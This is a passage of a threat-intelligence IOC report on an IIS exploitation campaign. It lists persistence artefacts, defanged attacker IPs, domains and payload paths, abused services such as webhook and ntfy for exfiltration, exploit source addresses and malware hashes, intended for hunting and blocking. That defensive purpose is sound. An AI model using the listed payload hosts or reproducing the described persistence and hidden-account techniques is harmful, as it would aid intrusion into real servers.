| Scheduled tasks `WinNetCacheSvc` (every 10 minutes, runs the binary with `--bypass`) and `WinNetCacheSvcBoot` (at start-up); Run key `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\WinNetCacheSvc` | TdAgent persistence | [AW] |
| Mutex `Global\TdAgentSingleInstance`; local listener on 127.0.0[.]1 port 18445 (pool bridge) or 19443 | TdAgent single-instance mutex and local listeners | [AW] |
| Local accounts `svc32` and `system32`; firewall rule name `RDP-3389` | Hidden encoded PowerShell creates the administrator accounts (Administrators and Remote Desktop Users, password never expires) and adds an inbound TCP 3389 allow rule with `netsh`; hunting indicators only | [BD] |
| Run value `suFvKXWtWck`, persistence folder `%APPDATA%\Microsoft\Windows\zzWsLgp` | Information stealer persistence, command and control 144.31.6[.]10:7444 | [FE], [ACT] |
| Scheduled tasks `ZV7HqjIjz5` and `ZV7HqjIjz5Svc`, alongside `WinComponent`, `WinUpdate`, `WinWatchdog` | Persistence of the EDR-killer and FleetAgent chain | [ACT] |
| Scheduled tasks `WinHostUpdate`, `WinHostBoot`, `WindowsTask`; Run value `WinHost` | Persistence of the WinHost miner | [ELH] |
| Scheduled task `SysSh2`; SQL Server Agent job `hwmjob`; services named `zc` followed by digits | Further task, job and service persistence | [FEC] |
| Run value `WinHealthMonitor` in the user Run key | Persistence of the RAT loaded by `svhost.exe` | [NA] |

## 6. Network Indicators

### 6.1 Payload delivery and command and control

| Indicator | Role | Source |
|---|---|---|
| 149.104.111[.]71 (paths `/x`, `/nw.exe`, `/hit?h=<computer>&u=<user>`; port 8090 reported) | Payload delivery and victim reporting, variant D | [AW], [FE], [H], [SYM], [BD], [ELH], [FEC], [NA] |
| 180.71.194[.]241:4999 and :5999 (path `/s`); port 1999 reported by Symantec; Field Effect also reports `/s` on port 9999 and `/c` on port 1999, requested via the decimal address 3024601841 | Batch file and script hosting | [AW], [H], [SYM], [FE], [ACT], [ELH], [FEC], [NA] |
| 134.255.225[.]217:8082 (`/get/9BA1ySBQj8/sb.bat`, `/get/IQUdpHFmpA/tesst.json`) | Batch and configuration hosting | [AW], [H], [ACT], [NA] |
| 132.243.175[.]158:8008 (`/FinalNimAgent.exe`) | Executable hosting | [AW], [FE], [H], [ACT], [ELH] |
| kaquanhao.oss-cn-hongkong.aliyuncs[.]com (`/svchost.exe`) | NukeRAT download host | [H], [AW] |
| 888317[.]xyz | TDGate command and control (resolves to shared CDN space) | [BP], [AW], [FEC] |
| td-pool-01.f1push-eino.workers[.]dev (paths `/Q1fc8a9OCb7AsC6f/wsTunnel`, `/Q1fc8a9OCb7AsC6f/poolGate`; Huntress also names `/pool` as mining pool address) | TDGate bootstrap on Cloudflare Workers | [BP], [FE], [H], [FEC] |
| gulf.moneroocean[.]stream:443 | Mining pool embedded in `nw.exe` | [FE], [FEC] |
| 179.43.175[.]22, 179.43.175.22.nip[.]io (`/dl/avkiller_2d.zip`, `/dl/v8agent.exe`, `wss://.../agent`; Acronis also lists `/dl/credscan6.ps1` on the bare address) | FleetAgent V8 distribution and command and control; a credential-scanning script is served from the same host | [FE], [BP], [BD], [ACT], [FEC] |
| 45.248.9[.]172:8518 (`/image/tools/cve.exe`) | Payload source | [FE], [FEC] |
| 45.86.68[.]64 (`/1.ps1`) | Script download | [FE], [BP], [BD], [SYM], [AW], [FEC], [NA] |
| 129.226.91[.]205:8081 | PowerShell reverse shell, seen on a domain controller | [H], [ACT] |
| 38.102.85[.]181 | Invoke-ConPtyShell host | [H] |
| 45.39.198[.]18, c05.45-39-198-18.sslip[.]io | Source and command and control for `install.ps1` | [H], [BD], [ACT] |
| 38.33.137[.]0/24, including 38.33.137[.]165 (ports 3083, 3085, 30838, 30853, 30858; beacon on 21053), 38.33.137[.]163 (ports 3083, 8083) and 38.33.137[.]145 (ports 30858, 30585) | Stager infrastructure of the Cobalt Strike campaign; addresses and ports rotate | [BD], [SYM], [TD] |
| Beacon polling paths under `/Swagger/`, outdated Firefox 3.6 user agent, outbound TCP 4999 from PowerShell | Cobalt Strike beacon traffic | [BD], [R7] |
| 186.190.215[.]154 | Reported as suspicious; role not established | [AW] |
| 149.56.17[.]168:8384 (`/t/<64 hex>/Administrator_svc.ps1`, `/t/<64 hex>/EfsRuntime.cs.gz`, `/t/<64 hex>/recovery-stage.ps1`; observed token `9bafd61523102b2ea0501f3a7b56f53a547aecbee3e5d180aaa85c265ae9aef5`) | Script and archive hosting | [H] |
| 38.242.137[.]130:7000 (`/get/J4I2BWp1pD/netsrv.exe`) | Miner hosting | [H], [ACT] |
| 59.96.60[.]100:6767 (`/f`) | Batch file hosting | [H] |
| 104.243.43[.]115:443 | Private cryptominer pool | [H], [ACT] |
| hxxps://un[.]info[.]np/users/app_protected_files/af8edbbd-f352-4266-b02d-8c58c5c2206b/profile/20261294730111.aspx | Host of an ASPX web shell | [H], [ELH] |
| 134.255.225[.]217:8082 (`/get/uicaNWXeUJ/netsrv.exe`) | Miner hosting | [H], [ACT] |
| 38.33.129[.]162 (stager port 14571, path `/Jzoxe`; beacon port 49052), 38.33.135[.]99 (stager port 17296, path `/RMSpQ`; beacon port 31638) | Stager and beacon servers seen in SQL Server (non-IIS) activity with the same loader, the first from 30 November; beacon paths under `/Swagger/` | [BD] |
| `/Wmdrb` on the stager hosts | Stager script path | [BD], [R7], [SYM] |
| 212.83.162[.]37 (`/band.png`) | Source of `nvm.exe`, delivered disguised as a PNG file | [BD] |
| 149.71.98[.]81 | Scanner source sending NemesIIS check requests | [BD] |
| 177.72.161[.]228:443 | Source of hands-on follow-on activity after scanning | [BD] |
| 91.92.43[.]233:9091 (paths `/download/svhost.exe`, `/download/svchost.exe`) | Second-stage executable hosting, NemesIIS-End campaign | [SYM], [BD], [NA] |
| 89.180.86[.]231:8085 (`/get/4YPrxw6WQL/netsrv.exe`) | Executable hosting; the `/get/<10 characters>/` path scheme matches 134.255.225[.]217:8082 | [SYM] |
| 182.255.88[.]100 (`/install-1.bat`) | Batch loader hosting | [SYM], [ELH] |
| webcast-lou-operating-fellowship.trycloudflare[.]com (`/py2bd/install_user.ps1`) | Cloudflare quick tunnel hosting an installer script, NemesIIS-End campaign | [SYM] |
| 194.180.176[.]72, 195.178.110[.]48, 35.200.233[.]226 | Scanning sources | [SYM] |
| 23.166.88[.]6, 38.114.120[.]119 | Exploit sources on 10 December (08:56 and 09:47 UTC); the first sent an in-process `X-Marker` probe, the second a `NEMESIIS-RCE:` command to several WinSxS paths; both used the user agent `Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:137.0) Gecko/20100101 Firefox/137.0`, which is common on its own | [FE], [FEC] |
| 149.104.111[.]81 (`/x`) | Stager host used after 149.104.111[.]71 on one victim | [SYM], [AW] |
| 107.189.10[.]95 | Listed as secondary IP in the activity using the 149.104.111[.]71 stager; role not further described | [SYM] |
| 149.104.83[.]63 (`/x.ps1`, `/i.ps1`) | Host of the `x.ps1` stager and the `i.ps1` implant installer | [SYM], [BD] |
| 192.236.152[.]52, 188.253.112[.]109, 47.103.211[.]180, 69.48.229[.]121, 69.8.136[.]156, 92.118.204[.]235, 146.0.236[.]50, 43.167.217[.]64, 146.70.14[.]25 | Source addresses of activity seen by Previdian on 9 December; the same list includes 23.95.230[.]28 from section 6.3 | [P] |
| 130.94.109[.]54 | Stager host serving `x.ps1`, saved as `C:\Windows\Temp\b.dat` (seen 10 December) | [BD] |
| 154.66.106[.]155:8080 | Download host for `msedge.exe`, saved as `C:\Windows\Temp\svchost.exe` | [BD] |
| 130.12.182[.]25:8080 | Download host for `winhost.exe` | [BD], [ELH] |
| 104.223.123[.]137:30004 (`/file.exe`) | Download host for a shellcode loader pulled with curl by the IIS worker process after a connectivity test | [BD] |
| 91.224.92[.]155, 104.248.167[.]239, 64.227.29[.]56 | Added to the Rapid7 IOC list on 11 December next to the exploit source addresses of section 6.3; role not stated individually | [R7] |
| Beacon URIs `/Swagger/Display/ver2/v9.26/cloud/2A8GE` (GET) and `/Swagger/Define/ver2/v4.01/cloud/XLNZ7` (POST) on 38.33.137[.]165:21053; user agent `Mozilla/5.0 (Windows; U; Windows NT 5.1; fr; rv:1.9.2) Gecko/20100115 Firefox/3.6`; cookie name `8VN_9UCLRGUJLNXY5V9DBPGQ9GRK18AKHEBY`; POST parameter `_SAGVRQVD` | Cobalt Strike HTTP beacon configuration of the mass campaign | [BD], [R7] |
| 167.172.148[.]209:80 (`/7d7f94ffc8.ps1`) | Second-wave payload server; PowerShell under the IIS pool fetched the script, followed by SYSTEM privileges, ransom notes and files renamed to `.tmpab` and `.sorry` | [AW] |
| 130.94.37[.]220 | Payload delivery of a masqueraded `svchost.exe` associated with `/nw2.exe` | [AW] |
| 172.64.80[.]1 | Shared Cloudflare address seen as resolution of the command and control domains; do not block on this association alone | [AW] |
| 132.243.166[.]7 (`/VMware.exe`) | Payload host; PowerShell under the IIS worker saves the file as `v.exe` in the temp folder (seen 10 December) | [BD] |
| 87.118.88[.]159:8000 (`/ssr/Chrome-1.exe`, `/ssr/lake`) | Payload host for the Chrome-1 miner loader, reached with obfuscated `certutil` (seen 11 December) | [BD] |
| neme.excellentboy[.]xyz (`/nemesiis.exe`, `/msedge_http.dll`) | Payload host (seen 11 December) | [BD] |
| exoticamart.oss-ap-southeast-1.aliyuncs[.]com (`/fiz8WmvaGt4RoQie.exe`, `/9AQXNxD9Cn1WMU9.bin`) | Attacker-created Alibaba Cloud OSS bucket serving payloads fetched by `ml.ps1`; do not block the provider domain | [BD] |
| 198.211.104[.]54 | Beacon destination of the ransomware chain on Server 2012 R2; raw `GET /favicon.ico` with a spoofed Host header and a user agent beginning `Chrome-`; port not recovered | [H] |
| 156.246.93[.]111 (ports 8081 and 80, `/install.ps1`; also written as the decimal address 2633391471) | Loader download host reached by PowerShell under `w3wp.exe` (seen 11 to 14 December); search command lines for the decimal form too | [FE], [FEC] |
| 198.46.87[.]192 | Exploit source: first checker at 02:59 UTC on 10 December with user agent `Mozilla/5.0 (NemesIIS)`, in-process probe on 13 December, `X-C` command on 14 December | [FE], [FEC] |
| 162.243.23[.]150 | Exploit source sending an in-process `NEMESIIS-RCE:` probe in the nemesiis-go format with an `X-NemesIIS` run token | [FE], [FEC] |
| 160.30.50[.]119, 192.42.116[.]100, 192.42.116[.]108, 192.42.116[.]143, 192.42.116[.]144, 23.129.64[.]180 | Exploit sources with header input: `X-C` commands (the last four rotating every few requests together with 203.55.81[.]2 from section 6.3) or an `X-NT` probe (192.42.116[.]100) | [FE] |
| 146.19.49[.]222, 176.120.22[.]147, 107.172.10[.]154, 168.232.86[.]184, 185.93.68[.]89, 34.47.245[.]141, 34.84.39[.]66, 34.92.109[.]73 | Exploit sources: `X-Marker` probes (176.120.22[.]147 with a new user agent per request), an `X-Cmd` web shell payload (107.172.10[.]154), a `NEMESIIS-RCE:` checker (168.232.86[.]184, 185.93.68[.]89) and a WScript.Shell payload returning `X-Marker: PWNED-` (the three 34.x addresses) | [FE] |
| 167.150.100[.]93, 170.231.239[.]86, 206.189.117[.]150, 176.111.224[.]22 | Exploit probing on 13 December | [FE] |
| 45.138.12[.]0/24, including 45.138.12[.]6 and 45.138.12[.]48 | Operator using the `Nx-zD` marker | [FE] |
| 143.244.55[.]0/24 | Proxy pool of the nemesiis-go tool for `/owa/` bursts | [FE], [FEC] |
| 64.227.72[.]63, 165.22.200[.]180, 188.166.120[.]117, 178.62.234[.]98, 167.71.76[.]59, 178.128.246[.]176, 178.128.254[.]135, 159.223.230[.]42, 68.183.1[.]199, 188.166.51[.]155, 178.128.255[.]164, 167.71.66[.]220, 167.99.45[.]48, 178.62.233[.]225, 167.86.122[.]185, 5.189.159[.]37, 103.94.227[.]35, 43.133.180[.]96 | nemesiis-go hosts, each used for one run; for log review rather than blocking | [FE] |
| 195.178.110[.]106, 154.201.91[.]13, 45.248.159[.]181, 132.243.219[.]70, 85.155.15[.]137, 202.162.101[.]218, 191.217.215[.]31 | Sources of NemesIIS tool requests without the exploit | [FE] |
| 179.43.140[.]215 | Exploit source; Field Effect relays it as the variant E source, Acronis places it in the same cluster as the FleetAgent host 179.43.175[.]22 | [FE], [ACT] |
| 144.31.6[.]10:7444 | Command and control of the information stealer delivered from the Filebin drop | [FE], [ACT] |
| 172.245.80[.]44:443 | Command and control of the `nms` credential and machine-key collector after the PsRun loader | [FE], [ACT] |
| hxxps://nemesis-relay.infraestrutura-dab.workers[.]dev/nc.ps1; relay.coral-86.eu[.]org; nemesis-relay.coral-86-2.workers[.]dev | Launcher and relays of the `nms` collector; the last is a backup relay | [ACT] |
| 2.57.122[.]129 (ports 9099, 8080, 2052, 2082, 2086, 2095, 8880; `/inst<digits>.hta`, launched with `mshta.exe`) | HTA, scripts, XMRig miner and pool of the `wx` mining cluster | [FE], [ACT], [ELH] |
| 198.200.58[.]21 | Installer and pool infrastructure of the `c05` mining cluster, alongside 45.39.198[.]18 | [FE], [ACT] |
| 141.95.72[.]59:443, 15.235.234[.]199:443 | Connections of the `netsvc.exe` miner, alongside 104.243.43[.]115:443 | [ACT] |
| greedycat.oss-cn-hongkong.aliyuncs[.]com; 38.76.210[.]37:4434 | Host and command and control of a WDSEnum DLL sideloading payload | [ACT] |
| 45.3.54[.]103, 65.111.26[.]133, 79.133.42[.]141, 5.253.57[.]10 | Attacker source addresses named in the Acronis analysis | [ACT] |
| recorde.nameresolve[.]online | Command and control endpoints resolved by the EtherHiding implant (`msedge.exe`) | [DD] |
| 107.149.188[.]45; 113.20.3[.]196 | Direct TCP command and control of the Go implant `1.exe`; command and control of the MinerMonitor Node.js agent installed by `install-1.bat` | [DD] |
| 196.251.102[.]210; ssl.aaaaaaaa[.]cyou | Meterpreter command and control on a host that also mined; DNS lookup during installation of the NSSM-based miner from `jer1.exe` | [DD] |
| localaiphotoshop[.]com | Host of `rns.exe`, `mswsock.dll` and `ms-render.exe` | [ELH] |
| near-copper-alligator.myfilebase[.]com | IPFS gateway from which `main.exe` and `main.lua` were fetched | [ELH] |
| 177.231.251[.]14:8080 (`/m25.exe`) | Payload saved as `C:\Windows\Temp\zz.exe` and started | [ELH] |
| 69.48.229[.]90:443 (`/main.exe`) | Payload dropped to `C:\Users\Public` | [ELH] |
| 144.208.127[.]163:54346 (`/9/sspicli.dll`) | DLL placed in `C:\Users\Public\Music` | [ELH] |
| 162.35.108[.]23 (`/runtime.png`) | Saved as `runtime.dll` and loaded with `rundll32` | [ELH] |
| 172.105.169[.]125 | Host in an anonymous FTP transfer command | [ELH] |
| 186.240.199[.]73 (`cfa64.exe`, `run.exe`) | Executable delivery host | [ELH] |
| 64.176.59[.]221, 23.94.252[.]94 | Hosts in the first N-able indicator set; role not stated individually | [NA] |
| proxy2.plexmex1bcd[.]tech; 68.164.5[.]179; 43.163.227[.]71:443 | Domain from the 10 December update; address with 90 repeated connections in one case; HTTP POST beacon destination | [NA] |
| RAT C2 paths `bots/register`, `bots/poll`, `bots/result` with an `X-Bot-Secret` header; owner GUID `63ea7e71-dffd-4f44-9e4f-198188f7e4ff` | Command and control protocol of the RAT delivered as `svhost.exe` | [NA] |

### 6.2 Abused legitimate services

These are suitable for hunting in connection with `w3wp.exe` child processes, not for blanket blocking.

| Indicator | Use | Source |
|---|---|---|
| webhook[.]site | Reconnaissance and exfiltration | [AW] |
| ntfy[.]sh | Chunked POST exfiltration | [AW] |
| filebin[.]net/nemesiis2026/ (`*.ps1`), fetched with user agent `curl/8.5.0` | Script hosting | [FE], [BD], [ACT], [ELH], [FEC] |
| trycloudflare[.]com quick tunnels | Ephemeral hosting of loaders and installer scripts; the observed host is listed in section 6.1 | [SYM] |
| docushare.b-cdn[.]net (`GetDocumentByName.php`) | CDN-hosted zip dropped in `C:\Users\Public` | [ELH] |
| xmr-eu1.nanopool[.]org | Public mining pool looked up by `winhost.exe`; hunting only | [ELH] |
| eth.drpc[.]org, rpc.flashbots[.]net, rpc.mevblocker[.]io, eth.merkle[.]io | Public Ethereum RPC endpoints queried by the backdoor; alert on the source process, not the host name | [NA] |

### 6.3 Exploitation source addresses

Published by Blackpoint Cyber as sources of exploitation attempts [BP]. Many are in hosting provider ranges and will age quickly.

```
23.95.230[.]28      23.154.136[.]177    23.157.88[.]31      38.91.106[.]5
38.99.82[.]151      38.107.226[.]234    38.114.123[.]5      38.143.66[.]60
64.227.158[.]5      67.220.72[.]79      67.220.73[.]34      67.220.85[.]202
134.209.196[.]5     134.209.214[.]41    137.184.195[.]44    138.197.154[.]169
159.65.90[.]60      162.243.114[.]228   169.197.142[.]15    178.62.196[.]82
178.128.46[.]165    180.102.245[.]171   203.55.81[.]2       211.167.32[.]172
211.167.38[.]218    211.167.38[.]226    211.167.49[.]15     211.167.49[.]80
216.36.117[.]81
```

Additional addresses appear in a hunting query aggregated by ThreatDefence [TD], and Rapid7 lists them in its IOC section [R7]. On 11 December Rapid7 corrected 67.220.7[.]79 to 67.220.72[.]79 (already in the first list); ThreatDefence still lists both, so treat 67.220.7[.]79 as likely erroneous. Who first reported the others could not be established for this document:

```
23.166.88[.]28      23.166.88[.]129     23.166.88[.]228     38.75.137[.]171
38.91.106[.]108     38.91.107[.]112     38.114.120[.]119    67.220.7[.]79
68.164.5[.]119      68.168.29[.]21      68.168.29[.]23
```

## 7. Malware and File Hashes (SHA-256)

| Hash | File | Family and context | Source |
|---|---|---|---|
| `f004643fe2538eae4051661e0a567498d46c81c934bf0e0a8ea2ed454e39cc41` | `nw.exe`, dropped as `svchost.exe` | TDGate, Rust-based remote access and tunnelling implant; Symantec lists the same hash as a masqueraded beacon implant | [BP], [FE], [AW], [SYM], [FEC] |
| `92e0ef107b8f1091b57d552075417d246cb2ece5abef48c85da58d63c4bb7bbd` | Loader script | Variant D downloader | [FE], [H], [FEC] |
| `848b00a1917641c94c516f7df6f76cd15430067227fdcb8dbefb75645c8f2259` | `cve.exe` | Payload from 45.248.9[.]172 | [FE], [SYM], [FEC] |
| `958313a5d79f9746dfc993f86b27f14a5b1afde8828c4ce6b1a250317eb2a93e` | `v8agent.exe` / `winsvc.exe` | FleetAgent V8 (Go module `fleetagentv8`) | [BP], [ACT], [FEC] |
| `f7ad94dd80c54168eb486024dd143143543c0e930e4d6789d37b49c3d4088579` | `avkiller_2d.zip` | Deployment archive with suspected defence evasion tooling | [BP], [ACT], [FEC] |
| `64e12790ce9c2034a88f5ab07bbce5ff7f44a0709e06b908a52df239b0ab8cdb` | `WINMM.dll` | Sideloaded loader | [BP], [FE], [ACT], [FEC] |
| `a976f0d51770b827dc18a34203d5553d09c95834183e8a614b648ce5f8963e01` | `config_oegzvp.tmp` | Protected payload read by the loader | [BP], [FE], [ACT], [FEC] |
| `9783cdd475c54ec21a035b5035c80329fa14be830c71c7c133de06ed98ad86d8` | `zoom.exe` | Legitimately signed Zoom binary abused for sideloading. Do not block by hash; alert on execution from a temp staging folder | [FE], [ACT], [FEC] |
| `1a7e72ba208a6bf250530ff5b7796fda7aa23fb7db9ddcde0f894675b48529c0` | `recovery-stage.ps1` | Script from the 149.56.17[.]168 host | [H] |
| `1e2d3265e4b6eb47f79a5b0aa7c81e809aece78f302b328054dce44be4e11e96` | `Administrator_svc.ps1` | Script from the 149.56.17[.]168 host | [H] |
| `3759c83512fb5e5012177285393a5ddcc3b221ca426373da997d5dd7dc029adb` | Batch script `f` | Installs the netsrv miner and `tesst.json` configuration | [H] |
| `5ca0e85ccae777ee3e0ffcf3588bc7fe03229753f4e9e49331426ef7a28c1257` | Payload on the Alibaba Cloud object storage host | NukeRAT download | [H] |
| `904f2ba6d5a4d7d1987170f87d21b6d8c2cb32dc17bb2a3576e168ea2fd6dbb9` | `EfsRuntime.cs.gz` | Compressed source payload | [H] |
| `90a17fd47fe1042cd86ae32fba8d9a5ccdef6162578d9c384fe534112700fb64` | `Invoke-ConPtyShell.ps1` | Public reverse shell tool; hash of the public file | [H] |
| `99d8cac47b4375cc521d625fdbb3ef80dd735fb0b698c79b5d43dac1fb974820` | ASPX web shell | Older web shell | [H] |
| `9a8e9d587b570d4074f1c8317b163aa8d0c566efd88f294d9d85bc7776352a28` | `godpotato-net4.exe` | GodPotato privilege escalation tool | [H], [SYM] |
| `9b37d451a5ff56a337a5398713326e98b07f70c672e3a1fd642dfc68a016d97b` | `agent-windows-stable` | Rust miner dropper | [H] |
| `a50d9954c0a50e5804065a8165b18571048160200249766bfa2f75d03c8cb6d0` | `svchost.exe` | Malicious masqueraded binary | [H] |
| `7ae476e5512cfc5a1b8e43047ffd4e9d04b0e5d4ba80db5e1c0f3c99f655ebfe` | `FinalNimAgent.exe` | Nim-based agent | [H] |
| `0d3f761873a729132988c52770e8aa379724e582bf37fc917c07e05bed1a7fa3` | `tesst.json` | Miner configuration | [H] |
| `30f1d6969e87afd2412be26dcd1bf2327345a76f718c40bddd5691f6123d28a2` | `netsrv.exe` | Miner from 134.255.225[.]217 | [H], [ACT] |
| `29034afdc04c9ba19b0c14c4f62ac3adecebd161366f4dcb511f170b47bc4faa` | `netsrv.exe` | Miner from 38.242.137[.]130 | [H], [ACT] |
| `475c79bf20db3c9e6d3b6c2ccbce8720b304ef02a6a590012e1b5dc475a1b9db` | `p214e94.ps1` | PowerShell loader, NemesIIS-End campaign | [SYM] |
| `6cf67cc4f8db8c5d03f74398a2f07d7f83d281b6efe316a3e25459540cda32f5` | `c2py_watch_4c8e5c05.ps1` | Script of the `c2py` Python implant | [SYM] |
| `ec17d94799abc46b219f2cbcc46652857d2c5fb95b1434992398752385afdd37` | `run_support.ps1` | Script of the `c2py` Python implant | [SYM] |
| `0c1abd84493b0f6b8599c643fdfa448c3f48b50035f2df16e09f4d1f803e39b7` | `svchost.` + 5 random characters in `C:\Windows\System32` | Mallox ransomware sample, 698,880 bytes, run as SYSTEM | [BD] |
| `56813d5b3e613d332cb471b1a777c111a87cb16bfa568a23b639f7bc16b17666` | `nvm.exe` in `C:\Users\Public` | Dropper downloaded as `band.png` from 212.83.162[.]37; 5,475,328 bytes | [BD] |
| `49802358d111c1e28a9919f50cc3e42f146381ec27bf3135c32035866ff3f377` | PowerShell loader | Loader that injects the Cobalt Strike beacon | [TD], [R7], [ACT] |
| `1d40ff787d0c23b70fd2f2c16c1d863b0579a549ef3a02661d1022db64a6155c` | `b.ps1` (renamed `x.ps1`) | PowerShell stager from 149.104.83[.]63 | [SYM] |
| `eae2c9fb5158fcf58135f32912c6d53cae8ddf8c7022593463630b21a9f82cfe` | Not named | Listed as suspicious file in the `x.ps1` stager activity | [SYM] |
| `23b12f9cd7a3250d26bd329e4e3691028abf51f9061d9e6e9fc2cda1c7f73432` | Not named | Listed as suspicious file in the `x.ps1` stager activity | [SYM] |
| `dffb8d9dabf39a4c7acde03b7874cd697293aaa0526be7363fe3c68e1e72b764` | Not named | Listed as suspicious file in the `x.ps1` stager activity | [SYM] |
| `bfb26c32a47b6ddd438b9073067353a3b7dc8083402e7cb5b2330ff89fde023d` | `file.exe` | Shellcode loader downloaded from 104.223.123[.]137 | [BD] |
| `02c0fd66befa3ef31122fa7dcecf43510c1f067e93e43a0427ef98a72bcdecb0` | `default_jsbg.ashx` | Keyed web shell; hash computed by Field Effect from the Base64 in the write command, file creation not confirmed | [FE], [FEC] |
| `241e5259ce7f12e1b92d8cd6c60496ddd027bbb089955830415a561a1bb1119f` | `nw2.exe` | Stage 2 TdAgent backdoor delivered from 149.104.111[.]81 | [AW] |
| `358484b3cd2d1c737197a8ece8b174d0c4a981154a95dc81aaead02e50c0a5c3` | `stage1.txt` | Stage 1 PowerShell loader that fetches `nw2.exe` | [AW] |
| `a7ec1c094397b6c44e12d282254efd2c9e887cc3152a6ff22fd26c252db9b98c` | `x_fa37eeab7b.txt` | Stage 1 loader variant with a different campaign token | [AW] |
| `405b5839743f27d94390017b9c049eb370338f44cf4dc170a717a2d7d5aaa306` | `xt.txt` | Minimal test beacon of the same loader family | [AW] |
| `9546cd1caad69b97165ff260f7b779deb39a2834f73bf689e197c4a5b9a2ba85` | `.x19841f-u` | Dropped temporary file | [AW] |
| `802d0178d4577b71094561bf590cb682c0fb4fcb8d5797e6ad4c2ade4f23edb9` | `1.ps1` | PowerShell script with embedded payload, from 45.86.68[.]64 | [AW] |
| `1124fd548bb00538ffc65f1f4c90bbf61adee6f029abb3190b52a507576fb943` | `v.exe` | Executable downloaded as `VMware.exe` from 132.243.166[.]7 by PowerShell under the IIS worker | [BD] |
| `d245e274640e14121fed06ae492cae09832a07cf156deb44690796f75e37ba08` | `Chrome-111.exe` | Chrome-1 miner loader from 87.118.88[.]159:8000 | [BD] |
| `651c19579d6448c72974c71e595fd5053e633a4fbd2cf03d8f6eb1814c51cc08` | `payload.dat` | Payload of the MSBuild ransomware chain on Server 2012 R2 | [H] |
| `f0b037e52231c4e83a0eedac7662ff5dd968239dd24732b560eaecc45f0cc4bd` | `project.xml` | MSBuild project with the inline task of the same chain | [H] |
| `79b3b8b1760bb33a4040d6c4c7d23937492cc8805c0ed0d65bd0e942ebfe633d` | Decrypted DLL | Decrypted payload DLL of the same chain | [H] |
| `f55da5a1644f748d0fe6b7ee101a81df3f6c061a6e45d887a31f0a33b3b2cb79` | Not named | Tooling of the fileless loader operator, reported by other researchers | [FE] |
| `0b197845e99680fea65f703410a63b44dfee66341ca3ee240127f6d6ce27c2dc` | Not named | Tooling of the fileless loader operator, reported by other researchers | [FE] |
| `768c0cdbdeb30c0a261eabee8286fc673a6852d18ac920bc77b0eba2c54e5075` | Not named | Tooling of the fileless loader operator, reported by other researchers | [FE] |
| `9bbe13477917de0d3dcc1df205f8b0e02dc718c352535782ab0eff4e4cad5364` | Not named | Tooling of the fileless loader operator, reported by other researchers | [FE] |
| `e6c868b117119c29beb7d369093f8ee9690efacba12a8f666cdc139ca757ef9c` | Not named | Tooling of the fileless loader operator, reported by other researchers | [FE] |
| `9e684735a1345c850383abfafd7856d76ae00b0cc115b54e0e6a712a39bc41ab` | Not named | Tooling of the fileless loader operator, reported by other researchers | [FE] |
| `08647765735ed01360a42d314b5e322ce38be7ae93f3c6031d26349f1f764856` | Not named | Tooling of the fileless loader operator, reported by other researchers | [FE] |
| `42f6ad2519861fa5a4b95ec8bebc6f37c600c6f68acccb1410e0becf990603c7` | `memory_loader.dll`, written as `tmp<hex>.tmp` | Decrypted second stage of the EDR-killer chain loaded through `zoom.exe`; Elastic saw the same hash written by PowerShell on two hosts | [ACT], [ELH] |
| `70845295fef0c8939d1e3ee5700558f5a941b4fb680a1b899063cb0a26904f64` | Dropped driver | Vulnerable driver candidate (BYOVD) in the EDR-killer chain | [ACT] |
| `f83560719a0054cb9911811372d0fcb2d8b3704d30c5503cd0aeeccda3dc6b4b` | Dropped driver | Vulnerable driver candidate (BYOVD) in the EDR-killer chain | [ACT] |
| `5ab36c116767eaae53a466fbc2dae7cfd608ed77721f65e83312037fbd57c946` | `BootRepair.sys` | Dropped Lenovo driver in the EDR-killer chain | [ACT] |
| `a7692814db37ec6303d619f95f42d0448986cd588cd896613f4cc2111a983e53` | `p.ps1` | Information stealer build, build ID `77eea8ae-87d2-48e6-a62e-d1b68f9c6d96` | [ACT] |
| `d2fcf28897ddc2137141d838b734664ff7592e03fcd467a433a51cb4976b4fb1` | `wx.exe` | XMRig miner of the `wx` cluster | [ACT] |
| `c41c842d9797efa7f26197b5c878f4eaad740f32ec482c0822578a3b8f36c112` | `msedge.exe`, `svchost.exe`, `iis2shell.exe` | Implant that finds its command and control through EtherHiding on Polygon | [DD] |
| `ba135902eab767b17147f7b6352febb81ea40b624b1e7d89d82a86cb29a89f25` | `msedge.exe`, `fontdrvhost.exe` | EtherHiding implant, further build | [DD] |
| `3942c2478e7505d4bf14cbd6d7950ae80eca21d4e074137fa564f769993391ec` | `msedge.exe`, `fontdrvhost.exe` | EtherHiding implant, further build | [DD] |
| `304c528554cbe9dc262dd40cd8d1c8aeaa7fcfc748f456ea5dd86f13e7c91dd1` | `1.exe`, copied to `C:\ProgramData\windows-check-tools.exe` | Custom Go implant | [DD] |
| `b67e9477a0abebe0d9eafdb295c6f085dd8f003f368c138e5529f9e3e728ec6a` | `install-1.bat` | MinerMonitor Node.js agent and XMRig installer | [DD] |
| `3268f269371a81dbdce8c4eedffd8817c1ec2eadec9ba4ab043cb779c2f8a5d2` | `s.exe`, `SweetPotato.exe` | SweetPotato privilege escalation tool | [DD] |
| `1f9c4147e4f47efd381759bed6b84b9d058936a0e2d07846f3264837cc1d5b0f` | `jer1.exe` | WinRAR SFX installer of an NSSM-based coin miner | [DD] |
| `1f017b6c26ffc10fc4dba80fd1156573d280c58bcb1f618a47a5f5c4b6eee6e2` | DLL | Meterpreter communicating with 196.251.102[.]210 | [DD] |
| `b97191ad4bdd5a681304d037e1d09870dca0a82a7c35f98cdc69b3b53c770410` | `winhost.exe` | Mining payload, seen on two hosts | [ELH] |
| `874821f875cd379afcc8a041aeae03233b1ca38e70ce813f1695253ba9ba3235` | `agent.exe` / `logon32.exe` | Same file under two names; detection only | [ELH] |
| `b42cb4f7c7f085403e2e4fa58df1f5e781807bc13021ea982ba0ecea3e97352f` | `nxc.exe` | NetExec, a dual-use tool, seen executing | [ELH] |
| `8f5017d7ef7275b104eb17feb92a83b93ca3fb2288541e4489fa8e03211c12e7` | Not named | Tooling of the fileless loader operator, reported by other researchers | [FE] |
| `9448ecdf33ee8eec45a7f9b77419d33fc26bede73a0e91202767f4968584e6dd` | Not named | Tooling of the fileless loader operator, reported by other researchers | [FE] |
| `bc732ce1f66a627dc1f8c65e31e5bb032986694938a312171de3a1594af3246c` | Not named | Tooling of the fileless loader operator, reported by other researchers | [FE] |
| `66b1bb67e80b9db55f091d56f42c6e4b3c6886e928cb12a9e1f98730756c1c3a` | `webshell.asp` | Public ASP command web shell | [DD] |
